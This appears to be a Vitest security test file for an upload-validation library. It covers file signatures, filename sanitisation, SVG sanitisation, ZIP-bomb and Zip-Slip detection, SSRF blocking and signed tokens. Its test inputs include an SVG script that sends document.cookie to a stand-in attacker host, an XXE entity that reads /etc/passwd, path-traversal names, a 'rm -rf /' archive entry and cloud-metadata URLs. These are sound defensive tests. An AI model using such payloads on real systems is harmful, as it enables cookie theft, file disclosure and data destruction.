import JSZip from "jszip";
import { PDFDocument } from "pdf-lib";
import sharp from "sharp";
import { describe, expect, it } from "vitest";
import { createSignedStorageToken, verifySignedStorageToken } from "@ekasaar/storage";
import {
  ValidationError,
  assertPathInsideRoot,
  assertSafeExternalUrl,
  inspectZipSafety,
  sanitizeFilename,
  sanitizeSvgContent,
  validateUploadedFile,
} from "@ekasaar/validation";

describe("Security, File Signature Validation & Sanitization", () => {
  it("accepts genuine PDF and PNG binary signatures", async () => {
    const pdfDoc = await PDFDocument.create();
    pdfDoc.addPage([300, 300]);
    const pdfBytes = Buffer.from(await pdfDoc.save());

    const validPdf = await validateUploadedFile({
      originalName: "My Contract (Final).pdf",
      declaredMimeType: "application/pdf",
      buffer: pdfBytes,
      maxSizeBytes: 5 * 1024 * 1024,
    });
    expect(validPdf.extension).toBe("pdf");
    expect(validPdf.canonicalMimeType).toBe("application/pdf");

    const pngBytes = await sharp({
      create: { width: 32, height: 32, channels: 4, background: "#2563eb" },
    })
      .png()
      .toBuffer();

    const validPng = await validateUploadedFile({
      originalName: "avatar.png",
      declaredMimeType: "image/png",
      buffer: pngBytes,
      maxSizeBytes: 5 * 1024 * 1024,
    });
    expect(validPng.extension).toBe("png");
  });

  it("rejects spoofed binary signatures and Windows PE executables", async () => {
    // Plain HTML renamed to .pdf
    await expect(
      validateUploadedFile({
        originalName: "fake.pdf",
        declaredMimeType: "application/pdf",
        buffer: Buffer.from("<html><script>alert(1)</script></html>", "utf-8"),
        maxSizeBytes: 1024 * 1024,
      }),
    ).rejects.toMatchObject({ code: "INVALID_SIGNATURE" });

    // Windows MZ executable disguised as .txt
    await expect(
      validateUploadedFile({
        originalName: "payload.txt",
        declaredMimeType: "text/plain",
        buffer: Buffer.from([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00]),
        maxSizeBytes: 1024 * 1024,
      }),
    ).rejects.toMatchObject({ code: "EXECUTABLE_REJECTED" });
  });

  it("rejects mismatched MIME declarations and oversized files", async () => {
    const pngBytes = await sharp({
      create: { width: 16, height: 16, channels: 4, background: "#ffffff" },
    })
      .png()
      .toBuffer();

    await expect(
      validateUploadedFile({
        originalName: "photo.png",
        declaredMimeType: "application/pdf",
        buffer: pngBytes,
        maxSizeBytes: 1024 * 1024,
      }),
    ).rejects.toMatchObject({ code: "MIME_MISMATCH" });

    await expect(
      validateUploadedFile({
        originalName: "photo.png",
        declaredMimeType: "image/png",
        buffer: pngBytes,
        maxSizeBytes: 10,
      }),
    ).rejects.toMatchObject({ code: "FILE_TOO_LARGE", status: 413 });
  });

  it("sanitizes malicious filenames and blocks path traversal", () => {
    expect(sanitizeFilename("../../../etc/passwd.pdf", "pdf")).toBe("etc_passwd.pdf");
    expect(sanitizeFilename("CON.pdf", "pdf")).toBe("document.pdf");
    expect(sanitizeFilename("evil\x00script.svg", "svg")).toBe("evilscript.svg");

    expect(() => assertPathInsideRoot("/var/storage", "../etc/shadow")).toThrow(ValidationError);
  });

  it("strips XSS scripts, event handlers, XXE entities, and SSRF references from SVGs", () => {
    const maliciousSvg = `<svg xmlns="http://www.w3.org/2000/svg" onload="alert('xss')" viewBox="0 0 100 100">
      <script>fetch('https://attacker.tld/steal?c=' + document.cookie)</script>
      <foreignObject><iframe></iframe></foreignObject>
      <use href="http://169.254.169.254/latest/meta-data/" />
      <rect width="50" height="50" fill="#2563eb" onclick="evil()" />
    </svg>`;

    const clean = sanitizeSvgContent(maliciousSvg);
    expect(clean).toContain("<svg");
    expect(clean).toContain("<rect");
    expect(clean).not.toContain("<script");
    expect(clean).not.toContain("onload");
    expect(clean).not.toContain("onclick");
    expect(clean).not.toContain("foreignObject");
    expect(clean).not.toContain("169.254.169.254");

    expect(() =>
      sanitizeSvgContent(`<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg>&xxe;</svg>`),
    ).toThrow(ValidationError);
  });

  it("detects Zip-Slip traversal and high-ratio ZIP bombs", async () => {
    const slipZip = new JSZip();
    slipZip.file("../../evil.sh", "rm -rf /");
    const slipBuf = await slipZip.generateAsync({ type: "uint8array" });
    await expect(inspectZipSafety(slipBuf)).rejects.toMatchObject({ code: "ZIP_SLIP_DETECTED" });

    // Compression ratio bomb (highly repetitive zeroes exceeding strict test ratio of 5:1)
    const bombZip = new JSZip();
    bombZip.file("zeros.bin", Buffer.alloc(200_000, 0));
    const bombBuf = await bombZip.generateAsync({
      type: "uint8array",
      compression: "DEFLATE",
      compressionOptions: { level: 9 },
    });
    await expect(inspectZipSafety(bombBuf, { maxCompressionRatio: 5 })).rejects.toMatchObject({
      code: "ZIP_BOMB_RATIO",
    });
  });

  it("blocks private, loopback, and cloud metadata SSRF URLs", () => {
    expect(() => assertSafeExternalUrl("http://127.0.0.1:8080/admin")).toThrow(ValidationError);
    expect(() => assertSafeExternalUrl("http://169.254.169.254/latest/meta-data")).toThrow(
      ValidationError,
    );
    expect(() => assertSafeExternalUrl("http://192.168.1.15/internal")).toThrow(ValidationError);
    expect(() => assertSafeExternalUrl("file:///etc/passwd")).toThrow(ValidationError);
    expect(assertSafeExternalUrl("https://api.replicate.com/v1/predictions").hostname).toBe(
      "api.replicate.com",
    );
  });

  it("rejects expired or tampered signed storage tokens", () => {
    const secret = "unit-test-storage-secret-64-chars-0123456789abcdef";
    const valid = createSignedStorageToken(
      {
        op: "download",
        key: "guest/s1/2026-12-13/doc.pdf",
        fileName: "doc.pdf",
        exp: Math.floor(Date.now() / 1000) + 300,
      },
      secret,
    );
    expect(verifySignedStorageToken(valid, "download", secret)?.key).toBe(
      "guest/s1/2026-12-13/doc.pdf",
    );
    // Wrong operation rejected
    expect(verifySignedStorageToken(valid, "upload", secret)).toBeNull();
    // Tampered signature rejected
    expect(verifySignedStorageToken(`${valid}x`, "download", secret)).toBeNull();

    // Expired token rejected
    const expired = createSignedStorageToken(
      {
        op: "download",
        key: "guest/s1/2026-12-13/doc.pdf",
        exp: Math.floor(Date.now() / 1000) - 10,
      },
      secret,
    );
    expect(verifySignedStorageToken(expired, "download", secret)).toBeNull();
  });
});
